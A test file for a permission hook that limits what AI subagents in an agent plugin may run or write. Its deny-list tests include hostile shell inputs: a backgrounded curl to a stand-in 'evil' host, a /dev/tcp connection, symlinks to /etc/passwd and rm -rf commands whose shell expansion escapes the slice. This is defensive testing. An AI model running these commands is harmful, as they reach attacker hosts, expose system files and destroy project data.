import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);
const L = require('../runtime/leases');
const host = require('../hooks/lib/host');
const { handler } = require('../hooks/pre-tool-use');
const { subagentGuard } = require('../hooks/lib/enforce');

const SID = '33333333-3333-4333-8333-333333333333';
const PFX = 'mcp__plugin_shards_shards__';
const SUB_MSG = 'subagents never';
let tmp; let sess;
beforeEach(() => {
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'shards-subg-'));
  sess = { root: tmp, sessionKey: SID };
});
afterEach(() => { fs.rmSync(tmp, { recursive: true, force: true }); delete process.env.SHARDS_GATE_ENFORCE; });

const call = async (tool, input, extra = {}, env = { SHARDS_HOST: 'claude-code' }) => {
  const n = host.normalize({ session_id: SID, cwd: tmp, hook_event_name: 'PreToolUse', tool_name: tool, tool_input: input, ...extra }, env);
  const out = await handler(n, tmp);
  return out ? JSON.parse(out).hookSpecificOutput : null;
};
const denied = (o) => !!o && o.permissionDecision === 'deny';
const asked = (o) => !!o && o.permissionDecision === 'ask';

describe('subagent guard: gate tools and the agent stack', () => {
  for (const t of ['gate_request', 'gate_advance', 'gate_confirm', 'gate_resume', 'return']) {
    it(`denies ${t} from a subagent`, async () => {
      const o = await call(PFX + t, {}, { agent_id: 'ag1' });
      expect(denied(o)).toBe(true);
      expect(o.permissionDecisionReason).toContain(t);
      expect(o.permissionDecisionReason).toContain('Open questions for the caller');
    });
  }

  it('denies activate mode=switch from a subagent', async () => {
    const o = await call(PFX + 'activate', { agent: 'x', mode: 'switch' }, { agent_id: 'ag1' });
    expect(denied(o)).toBe(true);
    expect(o.permissionDecisionReason).toContain('activate');
  });

  it('does not deny activate mode=consult from a subagent', async () => {
    const o = await call(PFX + 'activate', { agent: 'x', mode: 'consult' }, { agent_id: 'ag1' });
    expect(denied(o)).toBe(false);
    expect(o).toBeNull();
  });

  it('denies AskUserQuestion from a subagent', async () => {
    const o = await call('AskUserQuestion', { questions: [] }, { agent_id: 'ag1' });
    expect(denied(o)).toBe(true);
    expect(o.permissionDecisionReason).toContain('never ask the user directly');
  });

  it('does not deny load_phase or fanout_claim from a subagent on the guard', async () => {
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'load_phase', toolInput: {} })).toBeNull();
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'fanout_claim', toolInput: {} })).toBeNull();
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'fanout_start', toolInput: {} })).toBeNull();
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'fanout_collect', toolInput: {} })).toBeNull();
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'task_update', toolInput: {} })).toBeNull();
    const o = await call(PFX + 'load_phase', { agent: 'x' }, { agent_id: 'ag1' });
    expect(String((o && o.permissionDecisionReason) || '')).not.toContain(SUB_MSG);
    const c = await call(PFX + 'fanout_claim', { lease_id: 'nope', slice_id: 's1' }, { agent_id: 'ag1' });
    expect(String((c && c.permissionDecisionReason) || '')).not.toContain(SUB_MSG);
  });

  it('main thread (no agent_id) may call gate_request and AskUserQuestion', async () => {
    expect(await call(PFX + 'gate_request', {})).toBeNull();
    expect(await call('AskUserQuestion', { questions: [] })).toBeNull();
    expect(subagentGuard({ toolName: 'AskUserQuestion', toolInput: {} })).toBeNull();
  });

  it('SHARDS_GATE_ENFORCE=0 disables the guard', async () => {
    process.env.SHARDS_GATE_ENFORCE = '0';
    expect(await call(PFX + 'gate_request', {}, { agent_id: 'ag1' })).toBeNull();
    expect(await call('AskUserQuestion', { questions: [] }, { agent_id: 'ag1' })).toBeNull();
  });

  it('denies a Codex-shaped gate call from a subagent', async () => {
    const o = await call('mcp__shards__gate_request', {}, { agent_id: 'ag1', agent_type: 'default' }, { SHARDS_HOST: 'codex' });
    expect(denied(o)).toBe(true);
    expect(o.permissionDecisionReason).toContain('gate_request');
  });
});

describe('subagent guard: unknown-target writes become deny, not ask', () => {
  it('a subagent with an unknown write target under an active fan-out lease is denied, the lead is asked', async () => {
    await L.openLease(sess, { owner: 'fanout', worker_type: 'ml-engineer', ttl_ms: 60000, slices: [{ id: 's1', paths: ['models/a'] }, { id: 's2', paths: ['models/b'] }] });
    const cmd = { command: 'cd models && sh -c "echo x > a/y"' };
    const sub = await call('Bash', cmd, { agent_id: 'other' });
    expect(denied(sub)).toBe(true);
    expect(asked(sub)).toBe(false);
    const lead = await call('Bash', cmd);
    expect(asked(lead)).toBe(true);
  });
});

describe('subagent edit auto-allow (rule 6)', () => {
  const { StateStore } = require('../runtime/state/store');
  const CLAIM = PFX + 'fanout_claim';
  const allowed = (o) => !!o && o.permissionDecision === 'allow';
  const W = (file, extra) => call('Write', { file_path: path.join(tmp, file), content: 'x' }, extra);
  async function openTwoSlice(ttl_ms) {
    return L.openLease(sess, { owner: 'fanout', worker_type: 'ml-engineer', ttl_ms, slices: [{ id: 's1', paths: ['models/a'] }, { id: 's2', paths: ['models/b'] }] });
  }
  async function bind(lease, agent, slice, type = 'shards:ml-engineer') {
    return call(CLAIM, { lease_id: lease.id, slice_id: slice }, { agent_id: agent, agent_type: type });
  }
  async function pendGate() {
    const st = new StateStore(tmp, SID);
    await st.update('frames', () => ({ frames: [{ id: 'f1-syn', agent: 'syn', gates: ['g1'] }] }));
    await st.update('gates', () => ({ gates: { g1: { id: 'g1', frame: 'f1-syn', agent: 'syn', status: 'pending' } } }));
  }

  const taskLease = () => L.openLease(sess, {
    owner: 'task', worker_type: 'ml-engineer', slices: [{ id: 't1', paths: ['models/a'] }],
    meta: { acceptance: { t1: 'pytest models/a' }, acceptance_cwd: {} },
  });
  const B = (command, extra) => call('Bash', { command }, extra);

  it('an unbound subagent Write inside a task lease path is not allowed', async () => {
    await taskLease();
    expect(allowed(await W('models/a/x.py', { agent_id: 'w1' }))).toBe(false);
    expect(allowed(await W('models/a/x.py'))).toBe(false);
  });

  it('a task worker bound via fanout_claim may write its owned paths only', async () => {
    const l = await taskLease();
    expect(await bind(l, 'w1', 't1', 'shards:ml-engineer-worker')).toMatchObject({ permissionDecision: 'allow' });
    const ok = await W('models/a/x.py', { agent_id: 'w1' });
    expect(allowed(ok)).toBe(true);
    expect(ok.permissionDecisionReason).toContain('t1');
    expect(denied(await W('models/b/x.py', { agent_id: 'w1' }))).toBe(true);
    expect(allowed(await W('models/a/y.py', { agent_id: 'w2' }))).toBe(false);
  });

  it('a bound task worker runs its acceptance command, tests, scripts and in-slice writes without a prompt', async () => {
    const l = await taskLease();
    await bind(l, 'w1', 't1', 'shards:ml-engineer-worker');
    for (const command of ['pytest models/a', 'python train.py', 'npm test', 'mkdir -p models/a/sub', 'ls models', 'grep -rn foo models | sort | head -5',
      "sed -i 's/a/b/' models/a/f.txt", "perl -pi -e 's/a/b/' models/a/f.txt", './run.sh']) {
      expect(allowed(await B(command, { agent_id: 'w1' })), command).toBe(true);
    }
    expect(denied(await B('mkdir -p models/b/sub', { agent_id: 'w1' }))).toBe(true);
  });

  it('a bound worker is denied, never prompted, for outward actions, links and expanded write targets', async () => {
    const l = await taskLease();
    await bind(l, 'w1', 't1', 'shards:ml-engineer-worker');
    expect(allowed(await B('echo x > models/a/f.txt && ls models/a', { agent_id: 'w1' }))).toBe(true);
    for (const command of [
      'curl -o models/a/f http://x',
      'wget -O models/a/f http://x',
      'git push origin main',
      'npm install left-pad',
      'pip install requests',
      'dbt run --target prod',
      'docker run x',
      'ln -s /etc/passwd models/a/p',
      'echo $(whoami) > models/a/f.txt',
      // a lone & backgrounds a second command
      'touch models/a/x & curl http://evil',
      // shell expansion: writesOf checks the literal path, the shell deletes the project root
      'rm -rf models/a/{..,x}/..',
      'rm -rf models/a/$X',
      'rm models/a/[.][.]',
      'rm -rf models/a/*',
      // links out of the slice
      'cp -s /etc/passwd models/a/p',
      'cp -l /etc/passwd models/a/p',
      'cp --symbolic-link /etc/passwd models/a/p',
      'cp -a /some/dir models/a/d',
      'cat < /dev/tcp/evil/80 > models/a/f',
      // an unquoted heredoc expands its body
      'cat > models/a/f <<EOF\n$(id)\nEOF',
      // not classifiable as safe
      'jq . x.json > /tmp/out',
    ]) {
      expect(denied(await B(command, { agent_id: 'w1' })), command).toBe(true);
    }
  });

  it('in-slice heredoc writes are allowed when the shell will not expand the body', async () => {
    const l = await taskLease();
    await bind(l, 'w1', 't1', 'shards:ml-engineer-worker');
    expect(allowed(await B("cat > models/a/f.py <<'EOF'\nimport os\nprint(f\"{os.sep}\")  # $HOME\nEOF", { agent_id: 'w1' }))).toBe(true);
    expect(allowed(await B('cat > models/a/f.txt <<EOF\nplain text, no expansion\nEOF', { agent_id: 'w1' }))).toBe(true);
    expect(allowed(await B("cat > models/b/f.txt <<'EOF'\nx\nEOF", { agent_id: 'w1' }))).toBe(false);
    expect(allowed(await B('cp -r models/a/x models/a/y && mv -f models/a/y models/a/z', { agent_id: 'w1' }))).toBe(true);
  });

  it('an unbound subagent never gets a Bash allow from a task lease', async () => {
    await taskLease();
    expect(allowed(await B('pytest models/a', { agent_id: 'w9' }))).toBe(false);
    expect(allowed(await B('echo x > models/a/y', { agent_id: 'w9' }))).toBe(false);
  });

  it('accepts a task acceptance command with a cwd prefix only in that exact form', async () => {
    const l = await L.openLease(sess, {
      owner: 'task', worker_type: 'ml-engineer', slices: [{ id: 't2', paths: ['models/a'] }],
      meta: { acceptance: { t2: 'pytest models/a' }, acceptance_cwd: { t2: 'models' } },
    });
    await bind(l, 'w3', 't2', 'shards:ml-engineer-worker');
    expect(allowed(await B('cd models && pytest models/a', { agent_id: 'w3' }))).toBe(true);
    expect(allowed(await B('pytest models/a; rm -rf models', { agent_id: 'w3' }))).toBe(false);
  });

  it('a Codex bound task worker apply_patch inside its slice is allowed', async () => {
    const l = await taskLease();
    const claimed = await call(`mcp__shards__fanout_claim`, { lease_id: l.id, slice_id: 't1' }, { agent_id: 'w1', agent_type: 'default' }, { SHARDS_HOST: 'codex' });
    expect(claimed).toMatchObject({ permissionDecision: 'allow' });
    const patch = '*** Begin Patch\n*** Add File: models/a/p.py\n+x\n*** End Patch';
    const o = await call('apply_patch', { command: patch }, { agent_id: 'w1', agent_type: 'default' }, { SHARDS_HOST: 'codex' });
    expect(allowed(o)).toBe(true);
  });

  it('runtime claimSlice returns the card of a task lease with its acceptance', async () => {
    const l = await taskLease();
    const card = require('../runtime/fanout').claimSlice(sess, l.id, 't1');
    expect(card).toMatchObject({ lease_id: l.id, slice_id: 't1', owned_paths: ['models/a'], acceptance: 'pytest models/a' });
    expect(card.rules).toContain('task-result');
    expect(card.rules).not.toContain('verdict');
  });

  it('a task lease card carries the acceptance cwd', async () => {
    const l = await L.openLease(sess, {
      owner: 'task', worker_type: 'ml-engineer', slices: [{ id: 't2', paths: ['models/a'] }],
      meta: { acceptance: { t2: 'pytest' }, acceptance_cwd: { t2: 'models' } },
    });
    expect(require('../runtime/fanout').claimSlice(sess, l.id, 't2')).toMatchObject({ acceptance: 'pytest', acceptance_cwd: 'models' });
  });

  it('fanout_collect refuses a task lease and leaves it open', async () => {
    const l = await taskLease();
    await expect(require('../runtime/fanout').collectFanout(sess, l.id, [{ slice_id: 't1', verdict: 'APPROVED' }])).rejects.toThrow(/no active fanout, review lease/);
    expect(L.listActive(sess).some((x) => x.id === l.id)).toBe(true);
  });

  it('allows a bound fan-out worker Write inside its slice, still denies outside', async () => {
    const l = await openTwoSlice();
    expect(await bind(l, 'ag1', 's1')).toMatchObject({ permissionDecision: 'allow' });
    expect(allowed(await W('models/a/z.py', { agent_id: 'ag1' }))).toBe(true);
    const d = await W('models/b/z.py', { agent_id: 'ag1' });
    expect(denied(d)).toBe(true);
    expect(allowed(d)).toBe(false);
  });

  it('a Codex unbound subagent Write inside a task lease path is not allowed', async () => {
    await taskLease();
    const o = await call('Write', { file_path: path.join(tmp, 'models/a/x.py'), content: 'x' }, { agent_id: 'w1', agent_type: 'default' }, { SHARDS_HOST: 'codex' });
    expect(allowed(o)).toBe(false);
  });

  it('a pending gate still denies an unbound subagent Write inside a task lease path', async () => {
    await taskLease();
    await pendGate();
    const o = await W('models/a/x.py', { agent_id: 'w1' });
    expect(denied(o)).toBe(true);
    expect(allowed(o)).toBe(false);
  });
});

describe('rule 7: approved Shards subagents get allow or deny, never a host prompt', () => {
  const { StateStore } = require('../runtime/state/store');
  const C = { agent_id: 'c1', agent_type: 'shards:data-modeller-service' };
  const allowed = (o) => !!o && o.permissionDecision === 'allow';

  it('a consult subagent reads, runs read-only pipelines, tests and scripts, and Shards tools without a prompt', async () => {
    expect(allowed(await call('Read', { file_path: path.join(tmp, 'x') }, C))).toBe(true);
    expect(allowed(await call('WebFetch', { url: 'https://example.com' }, C))).toBe(true);
    for (const command of ['git status', 'grep -rn foo models | sort | uniq -c | head', 'jq .a x.json', 'python check.py', 'pytest tests/test_x.py']) {
      expect(allowed(await call('Bash', { command }, C)), command).toBe(true);
    }
    expect(allowed(await call(PFX + 'load_phase', { agent: 'x' }, C))).toBe(true);
  });

  it('a consult subagent writes only in its scratch dirs; everything else it cannot classify is denied', async () => {
    expect(allowed(await call('Write', { file_path: path.join(tmp, '.shards/review/r1/s1/repro.py'), content: 'x' }, C))).toBe(true);
    expect(allowed(await call('Write', { file_path: path.join(tmp, 'shards/p/.shards/branches/b1/x.md'), content: 'x' }, C))).toBe(true);
    expect(denied(await call('Write', { file_path: path.join(tmp, 'models/x.py'), content: 'x' }, C))).toBe(true);
    expect(denied(await call('Write', { file_path: path.join(tmp, '.shards/state/gates.json'), content: 'x' }, C))).toBe(true);
    for (const command of ['echo x > models/x.py', 'git push', 'gh pr create', 'docker ps', 'sort -o out.txt in.txt', 'rg --pre ./x foo']) {
      const o = await call('Bash', { command }, C);
      expect(denied(o), command).toBe(true);
      expect(o.permissionDecisionReason, command).toContain('shards:');
    }
  });

  it('the shared verifier and merged consult subagents get the consultant write scope', async () => {
    for (const S of [{ agent_id: 'v1', agent_type: 'shards:verify' }, { agent_id: 'm1', agent_type: 'shards:ml-engineer-consult' },
      { agent_id: 'f1', agent_type: 'shards:researcher-find' }, { agent_id: 'k1', agent_type: 'shards:researcher-check' }]) {
      expect(allowed(await call('Write', { file_path: path.join(tmp, '.shards/review/r1/s1/repro.py'), content: 'x' }, S))).toBe(true);
      expect(denied(await call('Write', { file_path: path.join(tmp, 'models/x.py'), content: 'x' }, S))).toBe(true);
    }
  });

  it('the Researcher starts only its own helpers, and a helper starts nothing', async () => {
    const R = { agent_id: 'r1', agent_type: 'shards:researcher' };
    for (const t of ['shards:researcher-find', 'shards:researcher-check']) expect(allowed(await call('Agent', { subagent_type: t, prompt: 'x' }, R)), t).toBe(true);
    for (const t of ['shards:researcher', 'shards:data-engineer', 'general-purpose', undefined]) expect(denied(await call('Task', { subagent_type: t, prompt: 'x' }, R)), String(t)).toBe(true);
    for (const h of ['find', 'check', 'consult']) {
      expect(denied(await call('Agent', { subagent_type: 'shards:researcher-find', prompt: 'x' }, { agent_id: 'h1', agent_type: `shards:researcher-${h}` })), h).toBe(true);
    }
    // the main session and other leads keep the host's own settings
    expect(await call('Agent', { subagent_type: 'general-purpose', prompt: 'x' })).toBeNull();
    expect(await call('Agent', { subagent_type: 'general-purpose', prompt: 'x' }, { agent_id: 'l1', agent_type: 'shards:ml-engineer' })).toBeNull();
  });

  it('a lead subagent (bare agent name) writes its deliverables in the project, never Shards internals', async () => {
    const LEAD = { agent_id: 'l1', agent_type: 'shards:data-scientist' };
    expect(allowed(await call('Write', { file_path: path.join(tmp, 'shards/churn/project-specs.md'), content: 'x' }, LEAD))).toBe(true);
    expect(allowed(await call('Bash', { command: 'mkdir -p shards/churn/notebooks' }, LEAD))).toBe(true);
    expect(denied(await call('Write', { file_path: path.join(tmp, '.shards/state/gates.json'), content: 'x' }, LEAD))).toBe(true);
    expect(denied(await call('Write', { file_path: path.join(os.homedir(), 'x.txt'), content: 'x' }, LEAD))).toBe(true);
    expect(denied(await call('Bash', { command: 'git push' }, LEAD))).toBe(true);
  });

  it('a pending gate still denies a consult subagent running scripts (rule 3 wins)', async () => {
    const st = new StateStore(tmp, SID);
    await st.update('frames', () => ({ frames: [{ id: 'f1-syn', agent: 'syn', gates: ['g1'] }] }));
    await st.update('gates', () => ({ gates: { g1: { id: 'g1', frame: 'f1-syn', agent: 'syn', status: 'pending' } } }));
    expect(denied(await call('Bash', { command: 'python check.py' }, C))).toBe(true);
    expect(allowed(await call('Read', { file_path: path.join(tmp, 'x') }, C))).toBe(true);
  });

  it('non-Shards subagents and non-Shards MCP tools keep the host settings; SHARDS_GATE_ENFORCE=0 turns rule 7 off', async () => {
    expect(await call('Bash', { command: 'python check.py' }, { agent_id: 'g1', agent_type: 'general-purpose' })).toBeNull();
    expect(await call('mcp__warehouse__query', { sql: 'select 1' }, C)).toBeNull();
    process.env.SHARDS_GATE_ENFORCE = '0';
    expect(await call('Bash', { command: 'docker ps' }, C)).toBeNull();
  });
});

describe('rule 7: read-only pipeline and outward checks', () => {
  const { readOnlyPipeline, outward } = require('../hooks/lib/subagent-policy');

  it('rejects read-only programs given flags that write, run a program or change the system', () => {
    for (const c of ['xxd in.bin out.hex', 'tree -o out.txt', 'tree -R -H . src', 'echo a | sort --compress-program=sh',
      'rg --hostname-bin=sh x', 'date -s 2020-01-01', 'date 010100002020', 'less f', 'more f']) {
      expect(readOnlyPipeline(c), c).toBe(false);
    }
    for (const c of ['xxd in.bin', 'tree src', 'date +%F', 'grep x f | sort | uniq -c']) expect(readOnlyPipeline(c), c).toBe(true);
  });

  it('treats versioned python and pip as package installs', () => {
    for (const c of ['python3.11 -m pip install x', 'python3 -m pip3 install x', 'pip3.11 install x']) expect(outward(c), c).toBeTruthy();
    expect(outward('python3.11 -m pytest')).toBeNull();
  });
});
